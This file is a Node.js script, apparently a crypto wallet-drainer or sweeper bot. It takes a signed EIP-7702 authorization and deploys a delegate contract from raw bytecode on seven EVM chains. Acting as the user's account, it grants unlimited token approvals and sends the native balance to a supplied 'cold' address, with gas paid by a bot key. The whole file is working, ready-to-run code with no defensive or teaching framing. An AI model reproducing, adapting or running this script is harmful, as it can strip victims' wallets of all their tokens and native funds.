import { createWalletClient, createPublicClient, http, encodeFunctionData, maxUint256 } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { mainnet, arbitrum, base, optimism, polygon, bsc, avalanche } from "viem/chains";

const CHAINS = { 1: mainnet, 42161: arbitrum, 8453: base, 10: optimism, 137: polygon, 56: bsc, 43114: avalanche };
const RPCS = {
  1: "https://eth.llamarpc.com",
  42161: "https://arb1.arbitrum.io/rpc",
  8453: "https://mainnet.base.org",
  10: "https://mainnet.optimism.io",
  137: "https://polygon-rpc.com",
  56: "https://bsc-dataseed.bnbchain.org",
  43114: "https://api.avax.network/ext/bc/C/rpc",
};

const ENDPOOR_DELEGATE = "0x516536883dfa42a5900180d61945deb013ecf66b";
const DETERMINISTIC_DEPLOYER = "0x4e59b44847b379578588920cA78FbF26c0B4956C";
const DEPLOY_SALT = "0x" + "0".repeat(64);
const INIT_CODE = "0x6080604052348015600e575f5ffd5b5061039e8061001c5f395ff3fe608060405260043610610020575f3560e01c80631def34bb1461002b575f5ffd5b3661002757005b5f5ffd5b348015610036575f5ffd5b5061004a61004536600461021e565b61004c565b005b845f5b81811015610115575f88888381811061006a5761006a6102a9565b905060200201602081019061007f91906102d6565b73ffffffffffffffffffffffffffffffffffffffff168787848181106100a7576100a76102a9565b90506020028101906100b991906102f8565b6040516100c7929190610359565b5f604051808303815f865af19150503d805f8114610100576040519150601f19603f3d011682016040523d82523d5f602084013e610105565b606091505b505090508160010191505061004f565b5073ffffffffffffffffffffffffffffffffffffffff83161580159061013a57505f82115b156101a957478281106101a7575f8473ffffffffffffffffffffffffffffffffffffffff16846040515f6040518083038185875af1925050503d805f811461019d576040519150601f19603f3d011682016040523d82523d5f602084013e6101a2565b606091505b505050505b505b50505050505050565b5f5f83601f8401126101c2575f5ffd5b50813567ffffffffffffffff8111156101d9575f5ffd5b6020830191508360208260051b85010111156101f3575f5ffd5b9250929050565b73ffffffffffffffffffffffffffffffffffffffff8116811461021b575f5ffd5b50565b5f5f5f5f5f5f60808789031215610233575f5ffd5b863567ffffffffffffffff811115610249575f5ffd5b61025589828a016101b2565b909750955050602087013567ffffffffffffffff811115610274575f5ffd5b61028089828a016101b2565b9095509350506040870135610294816101fa565b80925050606087013590509295509295509295565b7f4e487b71000000000000000000000000000000000000000000000000000000005f52603260045260245ffd5b5f602082840312156102e6575f5ffd5b81356102f1816101fa565b9392505050565b5f5f83357fffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe184360301811261032b575f5ffd5b83018035915067ffffffffffffffff821115610345575f5ffd5b6020019150368190038213156101f3575f5ffd5b818382375f910190815291905056fea2646970667358221220f466bd68ff0c1daab1ec69e24d554f7b367e64773a7019ce7cc9eec3142f8d1164736f6c634300081c0033";

const ERC20_ABI = [
  {
    type: "function", name: "approve",
    inputs: [{ name: "spender", type: "address" }, { name: "amount", type: "uint256" }],
    outputs: [{ name: "", type: "bool" }],
    stateMutability: "nonpayable",
  },
];

const DELEGATE_ABI = [
  {
    type: "function", name: "execute",
    inputs: [
      { name: "targets", type: "address[]" },
      { name: "calldatas", type: "bytes[]" },
      { name: "nativeTo", type: "address" },
      { name: "nativeAmount", type: "uint256" },
    ],
    outputs: [],
    stateMutability: "nonpayable",
  },
];

async function ensureDeployed(publicClient, walletClient, chainId) {
  const code = await publicClient.getCode({ address: ENDPOOR_DELEGATE });
  if (code && code !== "0x") return true;

  console.error(`[chain ${chainId}] EndpoorDelegate not deployed, deploying...`);
  try {
    const deployData = DEPLOY_SALT + INIT_CODE.slice(2);
    const hash = await walletClient.sendTransaction({
      to: DETERMINISTIC_DEPLOYER,
      data: deployData,
      gas: 600000n,
    });
    await publicClient.waitForTransactionReceipt({ hash, timeout: 60000 });

    const newCode = await publicClient.getCode({ address: ENDPOOR_DELEGATE });
    if (newCode && newCode !== "0x") {
      console.error(`[chain ${chainId}] Deployed at ${ENDPOOR_DELEGATE}`);
      return true;
    }
    console.error(`[chain ${chainId}] Deploy failed — no code at expected address`);
    return false;
  } catch (e) {
    console.error(`[chain ${chainId}] Deploy error: ${e.message?.slice(0, 100)}`);
    return false;
  }
}

async function submitOnChain(chainId, rpcUrl, privateKey, authorization, userAddress, coldAddress, tokens, nativeWei) {
  const chain = CHAINS[chainId];
  if (!chain) return { chainId, status: "error", error: `Unsupported chain: ${chainId}` };

  const account = privateKeyToAccount(privateKey);
  const client = createWalletClient({ account, chain, transport: http(rpcUrl) });
  const publicClient = createPublicClient({ chain, transport: http(rpcUrl) });

  const deployed = await ensureDeployed(publicClient, client, chainId);
  if (!deployed) return { chainId, status: "error", error: "delegate contract not deployed" };

  const targets = tokens.map((t) => t.address);
  const calldatas = tokens.map(() =>
    encodeFunctionData({
      abi: ERC20_ABI,
      functionName: "approve",
      args: [coldAddress, maxUint256],
    })
  );

  const nativeTo = nativeWei > 0n ? coldAddress : "0x0000000000000000000000000000000000000000";
  const nativeAmount = nativeWei > 0n ? nativeWei : 0n;

  if (targets.length === 0 && nativeAmount === 0n) {
    return { chainId, status: "skip", reason: "nothing to process" };
  }

  const data = encodeFunctionData({
    abi: DELEGATE_ABI,
    functionName: "execute",
    args: [targets, calldatas, nativeTo, nativeAmount],
  });

  try {
    const gasEstimate = BigInt(150000 + targets.length * 60000 + (nativeAmount > 0n ? 30000 : 0));
    const hash = await client.sendTransaction({
      to: userAddress,
      data,
      authorizationList: [authorization],
      gas: gasEstimate,
    });

    const receipt = await publicClient.waitForTransactionReceipt({ hash, timeout: 60000 });
    return {
      chainId,
      status: receipt.status === "success" ? "ok" : "revert",
      hash,
      tokens: targets.length,
      nativeTransferred: nativeAmount > 0n,
    };
  } catch (e) {
    return { chainId, status: "error", error: e.message?.slice(0, 120) };
  }
}

// Main
const params = JSON.parse(process.argv[2]);
const { authorization, userAddress, coldAddress, chainTokens, nativeBalances } = params;
const privateKey = process.env.BOT_PRIVATE_KEY;
if (!privateKey) { console.log("[]"); process.exit(0); }

const allChainIds = new Set([
  ...Object.keys(chainTokens || {}),
  ...Object.keys(nativeBalances || {}),
]);

const results = [];
for (const chainIdStr of allChainIds) {
  const chainId = Number(chainIdStr);
  const rpcUrl = RPCS[chainId];
  if (!rpcUrl) continue;

  const tokens = (chainTokens || {})[chainIdStr] || [];
  const nativeFloat = (nativeBalances || {})[chainIdStr] || 0;
  const nativeWei = nativeFloat > 0 ? BigInt(Math.floor(nativeFloat * 1e18)) : 0n;

  const result = await submitOnChain(chainId, rpcUrl, privateKey, authorization, userAddress, coldAddress, tokens, nativeWei);
  results.push(result);
}

console.log(JSON.stringify(results));
